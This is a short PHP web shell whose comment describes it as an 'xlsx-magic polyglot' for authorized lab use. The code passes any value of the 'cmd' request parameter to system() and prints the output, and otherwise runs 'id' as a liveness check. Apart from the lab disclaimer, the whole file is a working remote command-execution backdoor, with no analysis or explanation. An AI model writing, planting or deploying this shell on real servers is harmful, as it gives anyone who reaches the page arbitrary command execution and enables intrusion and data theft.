<?php
/* xlsx-magic polyglot webshell - authorized lab use */
if(isset($_REQUEST['cmd'])) { echo "<pre>"; system($_REQUEST['cmd']); echo "</pre>"; }
else { echo "alive:"; system('id'); }
?>
